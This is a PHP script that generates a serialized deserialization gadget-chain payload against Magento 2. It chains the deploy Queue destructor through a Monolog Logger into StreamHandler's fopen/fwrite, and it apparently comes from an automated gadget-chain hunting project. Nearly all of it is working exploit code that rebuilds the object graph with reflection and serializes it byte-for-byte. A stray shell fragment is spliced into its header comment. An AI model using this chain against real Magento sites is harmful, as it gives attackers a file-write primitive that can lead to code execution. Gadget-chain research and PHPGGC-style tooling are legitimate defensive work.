<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: fw-deploy-queue-monolog
 * chain: FW-02: Magento\Deploy\Process\Queue::__destruct() -> logger->info() -> Monolog\Logger -> StreamHandler::write() -> fopen()+fwrite() set -u ROOT=$(cd "$(dirname "$0")/../.." && pwd) cd "$ROOT" \|\| exit 1
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-deploy-queue-monolog.php > payload.ser
 */

namespace Magento\Deploy\Process {
#[\AllowDynamicProperties]
class Queue {
    public $packages;
    public $processIds;
    public $inProgress;
    public $maxProcesses;
    public $maxExecTime;
    public $appState;
    public $localeResolver;
    public $resourceConnection;
    public $logger;
    public $deployPackageService;
    public $options;
    public $start;
    public $lastJobStarted;
    public $logDelay;
}
}

namespace Magento\Deploy\Package {
#[\AllowDynamicProperties]
class Package {
    public $packagePool;
    public $fileNameResolver;
    public $area;
    public $theme;
    public $locale;
    public $isVirtual;
    public $preProcessors;
    public $postProcessors;
    public $files;
    public $map;
    public $parent;
    public $parentPackages;
    public $state;
    public $params;
    public $packageDefaultValues;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class Logger {
    public $name;
    public $handlers;
    public $processors;
    public $microsecondTimestamps;
    public $timezone;
    public $exceptionHandler;
    public $logDepth;
    public $detectCycles;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug;
}
}

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class StreamHandler {
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $inodeUrl;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/magento2/src/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Magento\\Deploy\\Process\\Queue'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Magento\\Deploy\\Process\\Queue\x00packages", "\x00Magento\\Deploy\\Process\\Queue\x00processIds", "\x00Magento\\Deploy\\Process\\Queue\x00inProgress", "\x00Magento\\Deploy\\Process\\Queue\x00maxProcesses", "\x00Magento\\Deploy\\Process\\Queue\x00maxExecTime", "\x00Magento\\Deploy\\Process\\Queue\x00appState", "\x00Magento\\Deploy\\Process\\Queue\x00localeResolver", "\x00Magento\\Deploy\\Process\\Queue\x00resourceConnection", "\x00Magento\\Deploy\\Process\\Queue\x00logger", "\x00Magento\\Deploy\\Process\\Queue\x00deployPackageService", "\x00Magento\\Deploy\\Process\\Queue\x00options", "\x00Magento\\Deploy\\Process\\Queue\x00start", "\x00Magento\\Deploy\\Process\\Queue\x00lastJobStarted", "\x00Magento\\Deploy\\Process\\Queue\x00logDelay"];
setp($v1, "packages", []);
setp($v1, "processIds", []);
$v5 = (new \ReflectionClass('Magento\\Deploy\\Package\\Package'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Magento\\Deploy\\Package\\Package\x00packagePool", "\x00Magento\\Deploy\\Package\\Package\x00fileNameResolver", "\x00Magento\\Deploy\\Package\\Package\x00area", "\x00Magento\\Deploy\\Package\\Package\x00theme", "\x00Magento\\Deploy\\Package\\Package\x00locale", "\x00Magento\\Deploy\\Package\\Package\x00isVirtual", "\x00Magento\\Deploy\\Package\\Package\x00preProcessors", "\x00Magento\\Deploy\\Package\\Package\x00postProcessors", "\x00Magento\\Deploy\\Package\\Package\x00files", "\x00Magento\\Deploy\\Package\\Package\x00map", "\x00Magento\\Deploy\\Package\\Package\x00parent", "\x00Magento\\Deploy\\Package\\Package\x00parentPackages", "\x00Magento\\Deploy\\Package\\Package\x00state", "\x00Magento\\Deploy\\Package\\Package\x00params", "\x00Magento\\Deploy\\Package\\Package\x00packageDefaultValues"];
setp($v5, "packagePool", null);
setp($v5, "fileNameResolver", null);
setp($v5, "area", "HUNT_FW_magento2q");
setp($v5, "theme", "t");
setp($v5, "locale", "l");
setp($v5, "isVirtual", null);
setp($v5, "preProcessors", null);
setp($v5, "postProcessors", null);
setp($v5, "files", []);
setp($v5, "map", []);
setp($v5, "parent", null);
setp($v5, "parentPackages", null);
setp($v5, "state", null);
setp($v5, "params", []);
setp($v5, "packageDefaultValues", ["area" => "base", "theme" => "Magento/base", "locale" => "default"]);
setp($v1, "inProgress", [0 => $v5]);
setp($v1, "maxProcesses", null);
setp($v1, "maxExecTime", null);
setp($v1, "appState", null);
setp($v1, "localeResolver", null);
setp($v1, "resourceConnection", null);
$v29 = (new \ReflectionClass('Monolog\\Logger'))->newInstanceWithoutConstructor();
$v29->__props = ["name", "handlers", "processors", "microsecondTimestamps", "timezone", "exceptionHandler", "logDepth", "detectCycles"];
setp($v29, "name", "exh");
$v32 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v32->__props = ["\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter", "\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00Monolog\\Handler\\StreamHandler\x00inodeUrl"];
setp($v32, "level", enum_of(\Monolog\Level::Debug));
setp($v32, "bubble", true);
setp($v32, "processors", []);
setp($v32, "formatter", null);
setp($v32, "streamChunkSize", 13421772);
setp($v32, "stream", null);
setp($v32, "url", "/data/phpggc-hunt/projects/magento2/exh/work/fw-deploy-queue.log");
setp($v32, "errorMessage", null);
setp($v32, "filePermission", null);
setp($v32, "useLocking", false);
setp($v32, "fileOpenMode", "a");
setp($v32, "dirCreated", null);
setp($v32, "retrying", false);
setp($v32, "inodeUrl", null);
setp($v29, "handlers", [0 => $v32]);
setp($v29, "processors", []);
setp($v29, "microsecondTimestamps", true);
$v49 = new \DateTimeZone("UTC");
setp($v29, "timezone", $v49);
setp($v29, "exceptionHandler", null);
setp($v29, "logDepth", 0);
setp($v29, "detectCycles", true);
setp($v1, "logger", $v29);
setp($v1, "deployPackageService", null);
setp($v1, "options", []);
setp($v1, "start", 0);
setp($v1, "lastJobStarted", 0);
setp($v1, "logDelay", null);

echo hunt_ws($v1);
}
